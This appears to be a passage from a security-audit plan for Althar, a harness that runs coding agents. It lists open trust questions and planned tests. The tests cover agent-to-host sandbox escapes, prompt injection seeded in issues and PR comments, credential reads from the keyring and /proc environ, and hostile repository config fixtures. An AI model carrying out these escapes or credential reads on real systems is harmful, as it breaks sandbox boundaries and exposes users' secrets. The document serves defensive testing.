    deep dive: no path pushes a branch without passing it.
- OpenSpec is research of its own (how it maps onto Althar's plans and
  tasks); its security side is the same as skills: files that steer agents.

### Which model audits

Decided (2026-10-15): the person subscribed to Claude, so the deep dive runs
on Claude Code with Opus 5.5 (`claude-opus-5-5`), the most capable model on
that subscription, at high effort for the reproduction steps. A second,
different model reviewing each step's findings stays worth having, but is
not required to start. The auditing sessions run as Althar tasks with
offline reader settings where possible, so the audit doesn't become a
finding.

## Open questions

- [ ] **What Althar promises.** `07` says the MVP is trusted-host execution
  and Althar must say so. Where does the person read that, and does the
  Flatpak change the promise? A one-page "what Althar protects you from, and
  what it doesn't" for the site and the first run.
- [ ] **Is a teammate's branch trusted?** Leads load repository config, and
  setup runs install scripts, for any branch a task starts from. Should a
  project's trust be per repository, per branch, per author?
- [ ] **Should mode `rules` ask about network access?** It would ask often
  (installs, fetching docs). Allow by domain, per project?
- [ ] **Who may set how a project runs?** Only the person, or agents with a
  card the person approves, or agents for the command but not the setup?
- [ ] **Agent telemetry.** Should Althar turn the agent CLIs' telemetry off
  by default, or leave it to the person's own settings?
- [ ] **Encryption at rest.** Is an unencrypted SQLite of every prompt
  acceptable for a desktop app, as most are, if the profile is 0700?
- [ ] **The keyring on Linux.** If Secret Service gives no prompt, do we
  accept it (as every Electron app does), or keep tokens behind a key of our
  own that agents can't reach?
- [ ] **agentaccess.txt identity** for a harness of harnesses: whose
  identifier binds, Althar's, the agent's, or both (stricter of)?
- [ ] **The setup outside the sandbox.** ADR-023 traded this for leads that
  start with dependencies installed. Keep it, but show it as a step the
  person can see and stop, with the command named?

## Environment notes from this task

- Worktree setup failed with `bun: command not found`: setup runs inside the
  Flatpak, whose PATH (`/app/bin:/usr/bin`) has no bun, not on the host
  where the person's bun is. The setup command itself is right for this
  repository, so it is unchanged. Making the Flatpak's setup find the
  person's toolchain means going through the bridge, which is exactly what
  finding 3 is about: decide that together with it.
- In this session a compound command that included `flatpak-spawn --host`
  was refused. The refusal did not say whether the rules or the person
  refused it.

## Deep-dive sequence

Implementation waits for the newest Althar; checks can start now. Each step
is a task, run with the audit model (Claude Opus 5.5), ending in confirmed
findings with a reproduction, a fix direction, and an ADR where a decision
changes.

1. **Agent-to-host escapes** (P0 1, 2, 3, 9; P1 8), done by reading and
   probing in [deep dive 1](security-deep-dive-1-agent-to-host.md); the
   end-to-end runs wait for the person. As planned: reproduce each end to
   end on Linux (Flatpak and AppImage) and macOS; a table of commands
   through `decide()`/`decideReader` per mode and role, kept as a test.
2. **Injection to action** (P0 5; P1 11, 13, 14; class 2): seed an issue
   and a PR comment, and see what a coordinator and a lead do with them;
   list every Althar tool by what it can change and whose authority it
   uses, and decide which need the person.
3. **Credentials on the machine** (P0 4, P1 10, P2 19): Secret Service from
   an agent on GNOME and KDE; `/proc/*/environ` during a push; what each
   account home holds and who reads it.
4. **Repository config and git** (P1 6, 7): fixture repositories with
   hostile `.claude/settings.json`, `.codex`, `.opencode`, `.git/config`
   and install scripts, run through a task, a review of a team PR and a
   review of an outside PR. These become a standing hostile-repo suite.
5. **The renderer and local servers** (P1 12, P2 20): IPC sender checks,
   CSP under `file://`, ToolServer token reachability from a sandboxed child.
6. **Supply chain and releases** (P2 15, 16): Linux signing, Actions
   pinning, binary resolution, OpenCode download, `bun.lock` audit.
7. **Privacy** (P2 17, 18): the flow table above made true and complete,
   agent telemetry, dev-61 before it merges, at-rest permissions.
8. **harness.fail scorecard and agentaccess.txt design**: score Althar on
   the 17 requirements after 1–4; an ADR for the deny layer, at both
   `rules.ts` and Althar's path-touching tools, and how it compiles into
   each agent; then the skills store and the "never pushed unless asked"
   overlay and push check, which share its delivery path.
